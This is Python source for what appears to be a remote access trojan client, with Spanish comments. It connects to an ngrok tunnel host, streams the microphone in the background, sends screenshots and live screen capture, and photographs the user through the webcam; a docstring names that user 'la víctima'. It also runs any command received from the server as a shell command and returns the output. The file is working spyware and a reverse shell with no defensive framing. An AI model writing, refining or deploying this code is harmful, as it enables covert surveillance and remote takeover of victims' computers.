import socket
import pyaudio
import subprocess
import os
import pyautogui
import io
from threading import Thread
import time

IP = "4.tcp.ngrok.io"  # Cambia a la IP del servidor
PORT = 15500
AUDIO_PORT = 8087  # Puerto para el audio

def send_audio():
    CHUNK = 1024
    FORMAT = pyaudio.paInt16
    CHANNELS = 1
    RATE = 44100

    p = pyaudio.PyAudio()
    stream = p.open(format=FORMAT, channels=CHANNELS,
                    rate=RATE, input=True,
                    frames_per_buffer=CHUNK)

    client_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    client_socket.connect((IP, AUDIO_PORT))

    while True:
        data = stream.read(CHUNK)
        client_socket.sendall(data)

def send_screenshot(s):
    """ Captura y envía la pantalla en tiempo real """
    while True:
        screenshot = pyautogui.screenshot()
        img_bytes = io.BytesIO()
        screenshot.save(img_bytes, format="PNG")
        s.sendall(img_bytes.getvalue() + b"<END>")
        time.sleep(0.5)  # Ajusta la velocidad de envío

def take_photo():
    """ Captura una foto de la víctima con la webcam """
    try:
        import cv2
        cam = cv2.VideoCapture(0)
        ret, frame = cam.read()
        if ret:
            img_bytes = cv2.imencode(".jpg", frame)[1].tobytes()
            return img_bytes
        cam.release()
    except Exception as e:
        return str(e).encode()

def main():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((IP, PORT))

    Thread(target=send_audio, daemon=True).start()

    while True:
        command = s.recv(1024).decode("utf-8")
        if command == "exit":
            break
        elif command == "take_photo":
            s.send(take_photo() + b"<END>")
        elif command == "screenshot":
            screenshot = pyautogui.screenshot()
            img_bytes = io.BytesIO()
            screenshot.save(img_bytes, format="PNG")
            s.sendall(img_bytes.getvalue() + b"<END>")
        elif command == "live_screen":
            send_screenshot(s)
        else:
            output = subprocess.getoutput(command)
            s.send(output.encode() + b"\n")

    s.close()

main()
